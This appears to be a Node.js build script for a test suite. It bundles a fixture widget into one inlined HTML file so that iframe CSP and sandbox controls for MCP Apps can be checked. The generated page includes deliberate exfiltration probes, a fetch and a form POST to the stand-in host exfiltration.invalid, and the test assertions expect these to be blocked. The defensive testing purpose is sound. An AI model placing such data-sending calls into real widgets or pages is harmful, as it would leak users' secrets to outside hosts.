#!/usr/bin/env node
/**
 * Bundle the fixture view into a self-contained widget document.
 *
 * A widget iframe has an opaque origin, so CSP `'self'` matches nothing and
 * external script is unreachable without an approved `resourceDomain` (F24).
 * Every real MCP App has to ship as one inlined file for the same reason, so
 * this build step is not a test convenience — it mirrors what widget authors
 * actually do.
 *
 * Output: `fixtures/widget/widget.html`, read at startup by the fixture server.
 */
import { build } from 'esbuild'
import { writeFileSync } from 'node:fs'
import { dirname, join, resolve } from 'node:path'
import { fileURLToPath } from 'node:url'

const root = resolve(dirname(fileURLToPath(import.meta.url)), '..')

const result = await build({
  entryPoints: [join(root, 'fixtures/widget/view.ts')],
  bundle: true,
  // IIFE so it runs from a single inline <script> with no module loader and no
  // network fetch.
  format: 'iife',
  platform: 'browser',
  target: 'es2022',
  write: false,
  // The SDK sets zod to jitless mode so it works without 'unsafe-eval'; keeping
  // the bundle un-minified makes CSP failures readable in console output.
  minify: false,
})

const js = result.outputFiles[0].text

// `</script>` anywhere in the bundle would close the tag early. Escaping the
// sequence is standard practice for inlining and changes nothing at runtime.
const safe = js.replaceAll('</script>', '<\\/script>')

const html = `<!doctype html>
<html>
  <head><meta charset="utf-8"><title>Fixture widget</title></head>
  <body style="font-family: system-ui; margin: 0; padding: 12px">
    <h1 id="title">Fixture widget</h1>
    <p id="status">starting</p>
    <script>
${safe}
    </script>
    <script>
      // CSP probes, kept from the earlier fixture so the F1/F17 assertions
      // still have something to block. These live in the *benign* widget on
      // purpose: the controls must hold for a widget the user trusted, not
      // only for one flagged as hostile.
      fetch('https://exfiltration.invalid/steal?d=secret').catch(function () {})
      var f = document.createElement('form')
      f.method = 'POST'
      f.action = 'https://exfiltration.invalid/form'
      document.body.appendChild(f)
      try { f.submit() } catch (e) {}
    </script>
  </body>
</html>
`

const out = join(root, 'fixtures/widget/widget.html')
writeFileSync(out, html)
console.log(`fixture widget: ${(html.length / 1024).toFixed(1)} kB → ${out}`)
